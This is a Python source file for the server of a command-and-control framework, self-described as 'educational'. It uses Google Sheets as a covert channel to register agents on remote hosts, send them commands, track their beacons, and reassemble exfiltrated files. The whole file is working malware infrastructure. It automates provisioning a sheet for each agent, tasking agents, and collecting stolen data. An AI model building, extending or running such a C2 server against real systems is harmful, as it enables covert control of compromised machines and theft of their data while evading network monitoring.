#!/usr/bin/env python3
"""
C2 Server - "Le Chef"
Developed by Maria

This monitors the master sheet for agents and manages communication.
"""
import time
from pathlib import Path
import sys

# Setup project imports
from common import import_helper

from common.config import (
    MASTER_SHEET_ID,
    C2_CREDENTIALS,
    MASTER_POLL_INTERVAL,
    AGENT_MONITOR_INTERVAL
)
from common.utils import get_timestamp, generate_task_id
from common.sheet_manager import MasterSheetManager
from common.master_setup import auto_setup_master

# Import server modules
try:
    from server.agent_session import AgentSession
    from server.file_reconstructor import FileReconstructor
except (ImportError, ModuleNotFoundError):
    # Running directly from server/ directory
    from agent_session import AgentSession
    from file_reconstructor import FileReconstructor


class C2Server:
    """Main C2 server controller"""

    def __init__(self):
        # Auto-setup master sheet if needed
        self.master_sheet_id = self._ensure_master_sheet()

        self.master_manager = MasterSheetManager(C2_CREDENTIALS, self.master_sheet_id)
        self.file_reconstructor = FileReconstructor()
        self.active_agents = {}  # agent_id -> AgentSession
        self.running = False
        self.registration_monitor_enabled = True  # Enable automatic agent provisioning

        # Initialize database for state caching
        from server.database import C2Database
        self.db = C2Database()
        print("[+] Local database initialized")

        # Initialize CLI server (Unix socket)
        from server.cli_server import CLIServer
        self.cli_server = CLIServer(self.db, self.master_manager)
        print("[+] CLI server initialized")

    def _ensure_master_sheet(self):
        """Ensure master sheet exists, create if needed"""
        global MASTER_SHEET_ID
        from common.config import save_master_sheet_id

        if MASTER_SHEET_ID is None:
            print("[*] No master sheet configured - auto-creating...")
            MASTER_SHEET_ID = auto_setup_master()
            # Save for agents and builders
            save_master_sheet_id(MASTER_SHEET_ID)
            return MASTER_SHEET_ID

        # Verify existing sheet is accessible
        try:
            test_manager = MasterSheetManager(C2_CREDENTIALS, MASTER_SHEET_ID)
            test_manager.get_all_agents()
            print(f"[+] Using existing master sheet: {MASTER_SHEET_ID}")
            # Save/update the config file in case it's missing
            save_master_sheet_id(MASTER_SHEET_ID)
            return MASTER_SHEET_ID
        except Exception as e:
            print(f"[!] Existing master sheet not accessible: {e}")
            print(f"[*] Creating new master sheet...")
            MASTER_SHEET_ID = auto_setup_master()
            # Save for agents and builders
            save_master_sheet_id(MASTER_SHEET_ID)
            return MASTER_SHEET_ID

    def monitor_registrations(self):
        """
        Monitor master sheet for pending agent registrations and provision sheets

        This implements the hybrid OAuth/Service Account architecture:
        1. Agent writes registration request (status='pending')
        2. C2 detects pending registration
        3. C2 creates agent sheet using OAuth (YOUR 15 GB quota)
        4. C2 shares sheet with agent's service account
        5. C2 updates master with sheet_id (status='registered')
        6. Agent polls and retrieves sheet_id
        """
        print("[*] Registration monitor started")
        print("[*] Will provision sheets for pending agents...")

        from common.sheet_manager import AgentSheetManager

        while self.running and self.registration_monitor_enabled:
            try:
                # Get agents waiting for sheet provisioning
                pending = self.master_manager.get_pending_registrations()

                if pending:
                    print(f"\n[!] Found {len(pending)} pending registration(s)")

                for agent in pending:
                    agent_id = agent.get('Agent_ID')
                    sa_email = agent.get('SA_Email')
                    hostname = agent.get('Hostname', 'unknown')

                    if not agent_id or not sa_email:
                        print(f"[!] Invalid registration (missing agent_id or sa_email): {agent}")
                        continue

                    print(f"\n[*] Provisioning sheet for agent: {agent_id[:8]}...")
                    print(f"    Hostname: {hostname}")
                    print(f"    SA Email: {sa_email}")

                    try:
                        # Create dedicated agent sheet (uses OAuth automatically)
                        sheet_title = f"Agent_{agent_id[:8]}"
                        print(f"[*] Creating sheet: {sheet_title}")
                        sheet_id = self.master_manager.create_sheet(sheet_title)
                        print(f"[+] Sheet created: {sheet_id}")

                        # Initialize agent sheet with proper tabs
                        print(f"[*] Initializing sheet tabs...")
                        agent_manager = AgentSheetManager(C2_CREDENTIALS, sheet_id)
                        agent_manager.initialize_agent_sheet()
                        print(f"[+] Sheet initialized")

                        # Share sheet with agent's service account
                        print(f"[*] Sharing sheet with agent's service account...")
                        self.master_manager.share_sheet(
                            sheet_id,
                            sa_email,
                            role='writer',
                            notify=False  # Don't email service accounts
                        )
                        print(f"[+] Sheet shared with {sa_email}")

                        # Update master registration with sheet_id and status
                        print(f"[*] Updating master registration...")
                        self.master_manager.update_agent_sheet_id(
                            agent_id,
                            sheet_id,
                            status='registered'
                        )

                        print(f"[+] Agent {agent_id[:8]}... provisioned successfully!")
                        print(f"    Sheet ID: {sheet_id}")
                        print(f"    Status: pending → registered")

                    except Exception as e:
                        print(f"[!] Failed to provision agent {agent_id[:8]}...: {e}")
                        import traceback
                        traceback.print_exc()

                        # Update status to 'error' so we don't retry indefinitely
                        try:
                            self.master_manager.update_agent_status(agent_id, 'error')
                        except:
                            pass

                # Sleep before next check
                time.sleep(30)  # Check every 30 seconds (reduced API calls)

            except KeyboardInterrupt:
                print("\n[*] Registration monitor stopped by user")
                break
            except Exception as e:
                print(f"[!] Registration monitor error: {e}")
                time.sleep(10)  # Continue monitoring even after errors

        print("[*] Registration monitor stopped")

    def discover_agents(self):
        """Poll master sheet for registered agents and sync to database"""
        try:
            agents = self.master_manager.get_all_agents()

            # Increment API call counter
            self.db.increment_api_call()

            for agent_record in agents:
                agent_id = agent_record.get('Agent_ID')

                if not agent_id:
                    continue

                # Sync agent to database
                self.db.upsert_agent(agent_record)

                # Check if this is a new agent
                if agent_id not in self.active_agents:
                    print(f"\n[!] NEW AGENT DISCOVERED")
                    print(f"    Agent ID: {agent_id}")
                    print(f"    Sheet ID: {agent_record.get('Sheet_ID')}")
                    print(f"    Hostname: {agent_record.get('Hostname')}")
                    print(f"    OS: {agent_record.get('OS')}")
                    print(f"    First Seen: {agent_record.get('First_Seen')}")

                    # Create session
                    session = AgentSession(
                        agent_id=agent_id,
                        sheet_id=agent_record.get('Sheet_ID'),
                        hostname=agent_record.get('Hostname'),
                        os_info=agent_record.get('OS'),
                        first_seen=agent_record.get('First_Seen')
                    )

                    self.active_agents[agent_id] = session

                else:
                    # Update existing agent
                    session = self.active_agents[agent_id]
                    last_beacon = agent_record.get('Last_Beacon', session.last_seen)
                    session.update_last_seen(last_beacon)
                    session.status = agent_record.get('Status', 'active')

        except Exception as e:
            print(f"[!] Error discovering agents: {e}")

    def monitor_agent(self, agent_id: str):
        """Monitor a specific agent for new data and sync to database"""
        session = self.active_agents.get(agent_id)
        if not session:
            return

        try:
            # Get tasks and sync to database
            tasks = session.get_all_tasks()
            self.db.increment_api_call()  # Count API call

            for task in tasks:
                task['agent_id'] = agent_id  # Add agent_id for database
                self.db.upsert_task(task)

            # Get heartbeats and update agent status
            heartbeats = session.get_heartbeats(1)
            if heartbeats:
                latest_hb = heartbeats[-1]
                self.db.update_agent_heartbeat(
                    agent_id,
                    float(latest_hb.get('CPU_Percent', 0.0)),
                    float(latest_hb.get('Memory_Percent', 0.0)),
                    bool(latest_hb.get('Network_Active', True))
                )

            # Get exfiltration data
            exfil_data = session.get_exfil_data()
            self.db.increment_api_call()  # Count API call

            if exfil_data:
                # Group by session
                grouped = self.file_reconstructor.group_by_session(exfil_data)

                for session_id, chunks in grouped.items():
                    # Analyze session
                    analysis = self.file_reconstructor.analyze_session(session_id, chunks)

                    # Sync exfil session to database
                    self.db.update_exfil_session(
                        session_id,
                        agent_id,
                        analysis['data_type'],
                        analysis['chunks_received'],
                        analysis['total_chunks'],
                        analysis['complete']
                    )

                    # Check if we've already processed this session
                    if session_id in session.exfil_sessions:
                        continue

                    if analysis['complete']:
                        print(f"\n[+] Complete session detected: {session_id}")
                        print(f"    Agent: {session.hostname} ({agent_id[:8]})")

                        # Reconstruct file
                        try:
                            output_path = self.file_reconstructor.reconstruct_session(
                                session_id,
                                chunks,
                                agent_id
                            )

                            # Mark as processed
                            session.exfil_sessions[session_id] = {
                                'output_path': output_path,
                                'timestamp': get_timestamp()
                            }

                        except Exception as e:
                            print(f"[!] Reconstruction failed: {e}")

        except Exception as e:
            print(f"[!] Error monitoring agent {agent_id[:8]}: {e}")

    def monitor_all_agents(self):
        """Monitor all active agents"""
        for agent_id in list(self.active_agents.keys()):
            self.monitor_agent(agent_id)

    def task_agent(self, agent_id: str, command: str, args: str = ''):
        """Send task to an agent"""
        session = self.active_agents.get(agent_id)
        if not session:
            print(f"[!] Agent not found: {agent_id}")
            return None

        task_id = generate_task_id()
        timestamp = get_timestamp()

        try:
            session.create_task(task_id, command, args, timestamp)
            print(f"[+] Task created: {task_id}")
            print(f"    Agent: {session.hostname} ({agent_id[:8]})")
            print(f"    Command: {command} {args}")
            return task_id

        except Exception as e:
            print(f"[!] Failed to create task: {e}")
            return None

    def list_agents(self):
        """Display list of active agents"""
        if not self.active_agents:
            print("\n[·] No agents registered")
            return

        print(f"\n{'=' * 80}")
        print(f"ACTIVE AGENTS ({len(self.active_agents)})")
        print(f"{'=' * 80}")

        for agent_id, session in self.active_agents.items():
            print(f"\n[{agent_id[:8]}] {session.hostname}")
            print(f"  OS: {session.os_info}")
            print(f"  Status: {session.status}")
            print(f"  First Seen: {session.first_seen}")
            print(f"  Last Seen: {session.last_seen}")
            print(f"  Sheet ID: {session.sheet_id}")
            print(f"  Sessions: {len(session.exfil_sessions)}")

    def run_daemon(self):
        """Run C2 server as daemon"""
        print("=" * 80)
        print("    AptSheet C2 Server - Educational Framework")
        print("=" * 80)
        print(f"\n[*] Master Sheet ID: {self.master_sheet_id}")
        print(f"[*] Master poll interval: {MASTER_POLL_INTERVAL}s")
        print(f"[*] Agent monitor interval: {AGENT_MONITOR_INTERVAL}s")
        print(f"[*] Registration monitor: {'ENABLED' if self.registration_monitor_enabled else 'DISABLED'}")
        print("\n[*] Starting background services...\n")

        self.running = True

        # Start CLI server
        self.cli_server.start()

        # Start registration monitor in background thread
        import threading
        if self.registration_monitor_enabled:
            registration_thread = threading.Thread(
                target=self.monitor_registrations,
                daemon=True,
                name="RegistrationMonitor"
            )
            registration_thread.start()
            print("[+] Registration monitor started in background")

        print("\n[*] Monitoring for agents...\n")

        last_master_poll = 0
        iteration = 0

        try:
            while self.running:
                iteration += 1
                current_time = time.time()

                # Poll master sheet periodically
                if current_time - last_master_poll >= MASTER_POLL_INTERVAL:
                    self.discover_agents()
                    last_master_poll = current_time

                # Monitor all agents
                if self.active_agents:
                    self.monitor_all_agents()
                else:
                    if iteration % 10 == 0:
                        print(f"[·] Waiting for agents... (iteration {iteration})")

                time.sleep(AGENT_MONITOR_INTERVAL)

        except KeyboardInterrupt:
            print("\n\n[*] C2 Server interrupted by user")
            self.running = False


def main():
    """Main entry point"""
    server = C2Server()
    server.run_daemon()


if __name__ == '__main__':
    main()
